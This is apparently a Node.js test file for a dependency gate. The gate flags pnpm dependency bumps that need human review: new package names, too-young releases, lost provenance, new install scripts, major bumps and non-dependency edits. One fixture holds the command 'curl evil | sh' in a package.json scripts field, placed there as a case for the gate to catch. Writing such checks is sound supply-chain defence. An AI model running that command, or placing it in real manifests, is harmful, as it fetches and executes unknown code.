import assert from "node:assert/strict";
import { test } from "node:test";

import {
  compareManifests,
  evaluate,
  minimumReleaseAgeMinutes,
  parseLockfilePackages,
  trustDowngrade,
} from "./dependency-gate.mjs";

const now = new Date("2026-12-15T00:00:00Z");
const daysAgo = (days) => new Date(now - days * 86_400_000).toISOString();

function lockfile(packages) {
  return [
    "lockfileVersion: '9.0'",
    "",
    "importers:",
    "",
    "  .:",
    "    dependencies:",
    "      not-a-package-key:",
    "        specifier: ^1.0.0",
    "",
    "packages:",
    "",
    ...packages.flatMap((key) => [
      `  '${key}':`,
      "    resolution: {integrity: sha512-x}",
      "",
    ]),
    "snapshots:",
    "",
    "  'snapshot-only@9.9.9': {}",
    "",
  ].join("\n");
}

const manifest = (dependencies) =>
  JSON.stringify({
    name: "app",
    private: true,
    scripts: { dev: "vite" },
    dependencies,
  });

function packument(name, versions) {
  return {
    name,
    time: Object.fromEntries(versions.map((v) => [v.version, v.time])),
    versions: Object.fromEntries(
      versions.map((v) => [
        v.version,
        {
          ...(v.trustedPublisher
            ? { _npmUser: { trustedPublisher: { id: "github" } } }
            : {}),
          ...(v.provenance
            ? { dist: { attestations: { provenance: {} } } }
            : {}),
          ...(v.scripts ? { scripts: v.scripts } : {}),
        },
      ]),
    ),
  };
}

function scenario({ files, registry }) {
  return evaluate({
    now,
    changedFiles: Object.keys(files.head),
    readFile: async (ref, path) => files[ref][path],
    fetchPackument: async (name) => {
      if (!registry[name]) throw new Error(`unexpected fetch of ${name}`);
      return registry[name];
    },
  });
}

const workspace = "packages:\n  - .\n\nminimumReleaseAge: 4320\n";

function bump({
  headPackages,
  registry,
  baseDeps = { a: "^1.0.0" },
  headDeps = baseDeps,
}) {
  return scenario({
    files: {
      base: {
        "react-spa/package.json": manifest(baseDeps),
        "react-spa/pnpm-lock.yaml": lockfile(["a@1.0.0", "@scope/b@2.0.0"]),
        "react-spa/pnpm-workspace.yaml": workspace,
      },
      head: {
        "react-spa/package.json": manifest(headDeps),
        "react-spa/pnpm-lock.yaml": lockfile(headPackages),
      },
    },
    registry,
  });
}

test("parses only the packages section, scoped names included", () => {
  const packages = parseLockfilePackages(
    lockfile(["a@1.0.0", "a@2.0.0", "@scope/b@2.0.0"]),
  );
  assert.deepEqual([...packages.keys()].sort(), ["@scope/b", "a"]);
  assert.deepEqual([...packages.get("a")].sort(), ["1.0.0", "2.0.0"]);
});

test("reads minimumReleaseAge, with pnpm's three days by default", () => {
  assert.equal(minimumReleaseAgeMinutes(workspace), 4320);
  assert.equal(minimumReleaseAgeMinutes("minimumReleaseAge: 60\n"), 60);
  assert.equal(minimumReleaseAgeMinutes(undefined), 4320);
});

test("a mature patch of a known package is eligible", async () => {
  const result = await bump({
    headPackages: ["a@1.0.1", "@scope/b@2.0.0"],
    headDeps: { a: "^1.0.1" },
    registry: {
      a: packument("a", [
        { version: "1.0.0", time: daysAgo(30) },
        { version: "1.0.1", time: daysAgo(5) },
      ]),
    },
  });
  assert.deepEqual(result.reasons, []);
  assert.equal(result.eligible, true);
  assert.deepEqual(result.added, ["a@1.0.1"]);
});

test("a new package name needs a person", async () => {
  const result = await bump({
    headPackages: ["a@1.0.0", "@scope/b@2.0.0", "evil@1.0.0"],
    registry: {},
  });
  assert.equal(result.eligible, false);
  assert.match(result.reasons.join("\n"), /adds a new package, `evil@1.0.0`/);
});

test("a version younger than minimumReleaseAge needs a person", async () => {
  const result = await bump({
    headPackages: ["a@1.0.1", "@scope/b@2.0.0"],
    registry: {
      a: packument("a", [
        { version: "1.0.0", time: daysAgo(30) },
        { version: "1.0.1", time: daysAgo(1) },
      ]),
    },
  });
  assert.equal(result.eligible, false);
  assert.match(
    result.reasons.join("\n"),
    /younger than react-spa's minimumReleaseAge/,
  );
});

test("a trust downgrade needs a person", async () => {
  const result = await bump({
    headPackages: ["a@1.0.1", "@scope/b@2.0.0"],
    registry: {
      a: packument("a", [
        { version: "1.0.0", time: daysAgo(30), trustedPublisher: true },
        { version: "1.0.1", time: daysAgo(5), provenance: true },
      ]),
    },
  });
  assert.equal(result.eligible, false);
  assert.match(result.reasons.join("\n"), /possible package takeover/);
});

test("a new install script needs a person, a kept one does not", async () => {
  const added = await bump({
    headPackages: ["a@1.0.1", "@scope/b@2.0.0"],
    registry: {
      a: packument("a", [
        { version: "1.0.0", time: daysAgo(30) },
        {
          version: "1.0.1",
          time: daysAgo(5),
          scripts: { postinstall: "node x.js" },
        },
      ]),
    },
  });
  assert.match(added.reasons.join("\n"), /adds an install script/);

  const kept = await bump({
    headPackages: ["a@1.0.1", "@scope/b@2.0.0"],
    registry: {
      a: packument("a", [
        {
          version: "1.0.0",
          time: daysAgo(30),
          scripts: { postinstall: "node x.js" },
        },
        {
          version: "1.0.1",
          time: daysAgo(5),
          scripts: { postinstall: "node x.js" },
        },
      ]),
    },
  });
  assert.equal(kept.eligible, true);
});

test("a direct major bump needs a person", async () => {
  const result = await bump({
    headPackages: ["a@2.0.0", "@scope/b@2.0.0"],
    headDeps: { a: "^2.0.0" },
    registry: {
      a: packument("a", [
        { version: "1.0.0", time: daysAgo(30) },
        { version: "2.0.0", time: daysAgo(10) },
      ]),
    },
  });
  assert.equal(result.eligible, false);
  assert.match(result.reasons.join("\n"), /new major version/);
});

test("a file outside the dependency files needs a person", async () => {
  const result = await scenario({
    files: {
      base: {},
      head: { ".github/workflows/ci.yml": "on: push" },
    },
    registry: {},
  });
  assert.equal(result.eligible, false);
  assert.match(result.reasons.join("\n"), /ci\.yml/);
});

test("package.json changes outside dependency ranges need a person", () => {
  const base = {
    name: "app",
    scripts: { dev: "vite" },
    dependencies: { a: "^1.0.0" },
  };
  assert.deepEqual(
    compareManifests(base, { ...base, dependencies: { a: "^1.0.1" } }, "p"),
    [],
  );
  assert.match(
    compareManifests(
      base,
      { ...base, scripts: { dev: "curl evil | sh" } },
      "p",
    ).join(),
    /more than dependency ranges/,
  );
  assert.match(
    compareManifests(
      base,
      { ...base, dependencies: { a: "^1.0.0", b: "^1.0.0" } },
      "p",
    ).join(),
    /adds, removes or reorders dependencies/,
  );
});

test("trust evidence: provenance after nothing is fine, nothing after provenance is not", () => {
  const meta = packument("a", [
    { version: "1.0.0", time: daysAgo(30) },
    { version: "1.1.0", time: daysAgo(20), provenance: true },
    { version: "1.2.0", time: daysAgo(10) },
    { version: "2.0.0-beta.1", time: daysAgo(15), trustedPublisher: true },
  ]);
  assert.equal(trustDowngrade(meta, "1.1.0"), undefined);
  assert.match(trustDowngrade(meta, "1.2.0"), /no trust evidence/);
  // A stable version is not held to a prerelease's evidence.
  assert.match(trustDowngrade(meta, "1.2.0"), /earlier version had provenance/);
});
